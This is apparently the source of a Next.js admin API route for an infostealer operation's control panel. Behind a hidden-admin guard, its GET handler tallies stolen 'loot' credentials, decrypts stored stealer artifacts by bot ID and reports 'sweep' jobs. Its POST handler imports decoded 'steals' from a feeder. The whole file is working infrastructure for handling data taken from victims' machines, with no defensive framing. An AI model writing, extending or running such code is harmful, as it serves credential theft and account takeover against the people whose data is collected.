import { NextResponse } from "next/server";
import { z } from "zod";
import { isAuthUser, requireHiddenAdminApi } from "@/lib/auth/guards";
import { prisma } from "@/lib/db";
import { openBlob } from "@/lib/campaigns/vault";
import { importSkxSections, SKX_SECTION_NAMES } from "@/lib/loot/skx";

export const dynamic = "force-dynamic";
export const maxDuration = 600;

const sectionSchema = z.object({
  kind: z.number().int().min(1).max(32),
  text: z.string().max(9_000_000).optional(),
  items: z.array(z.record(z.string(), z.unknown())).max(8000).optional(),
});

const bodySchema = z.object({
  action: z.literal("import"),
  botId: z.string().min(1).max(120),
  filename: z.string().max(160).optional(),
  sections: z.array(sectionSchema).max(400),
  runSweep: z.boolean().optional(),
});

/** GET /api/admin/loot/stealer — stealer loot + artifact + sweep summary. */
export async function GET(req: Request) {
  const admin = await requireHiddenAdminApi();
  if (!isAuthUser(admin)) return admin;
  const artifactId = new URL(req.url).searchParams.get("artifact");
  if (artifactId) {
    const row = await prisma.stealerArtifact.findFirst({ where: { id: artifactId, userId: admin.userId } });
    if (!row) return NextResponse.json({ error: "Artifact not found." }, { status: 404 });
    let payload: string | null = null;
    try { payload = openBlob(row.dataCipher); } catch { payload = null; }
    return NextResponse.json({ artifact: { id: row.id, botId: row.botId, sectionKind: row.sectionKind, sectionName: row.sectionName, name: row.name, size: row.size, createdAt: row.createdAt }, payload });
  }
  const [stealerLoot, artifactGroups, jobs, artifactsRecent] = await Promise.all([
    prisma.lootCredential.groupBy({ by: ["kind"], where: { userId: admin.userId, sourceKind: "STEALER" }, _count: { _all: true } }),
    prisma.stealerArtifact.groupBy({ by: ["sectionKind", "sectionName"], where: { userId: admin.userId }, _count: { _all: true }, _sum: { size: true } }),
    prisma.sweepJob.groupBy({ by: ["status"], where: { userId: admin.userId }, _count: { _all: true } }),
    prisma.stealerArtifact.findMany({ where: { userId: admin.userId }, orderBy: { createdAt: "desc" }, take: 30, select: { id: true, botId: true, sectionKind: true, sectionName: true, name: true, size: true, createdAt: true } }),
  ]);
  const lootTotal = stealerLoot.reduce((a, g) => a + g._count._all, 0);
  return NextResponse.json({
    loot: { total: lootTotal, byKind: Object.fromEntries(stealerLoot.map((g) => [g.kind, g._count._all])) },
    artifacts: {
      total: artifactGroups.reduce((a, g) => a + g._count._all, 0),
      bySection: artifactGroups.map((g) => ({ kind: g.sectionKind, name: g.sectionName || SKX_SECTION_NAMES[g.sectionKind] || `kind${g.sectionKind}`, count: g._count._all, bytes: g._sum.size ?? 0 })),
      recent: artifactsRecent,
    },
    sweep: Object.fromEntries(jobs.map((g) => [g.status, g._count._all])),
  });
}

/** POST /api/admin/loot/stealer — import one decoded steal (sections from the feeder). */
export async function POST(req: Request) {
  const admin = await requireHiddenAdminApi();
  if (!isAuthUser(admin)) return admin;
  const parsed = bodySchema.safeParse(await req.json().catch(() => null));
  if (!parsed.success) return NextResponse.json({ error: "Invalid request: { action:'import', botId, sections:[{kind,text}|{kind,items}] }." }, { status: 400 });
  try {
    const result = await importSkxSections(admin.userId, parsed.data.botId, parsed.data.sections, { runSweep: parsed.data.runSweep });
    return NextResponse.json({ ok: true, ...result });
  } catch (error) {
    return NextResponse.json({ error: error instanceof Error ? error.message : "Import failed." }, { status: 500 });
  }
}
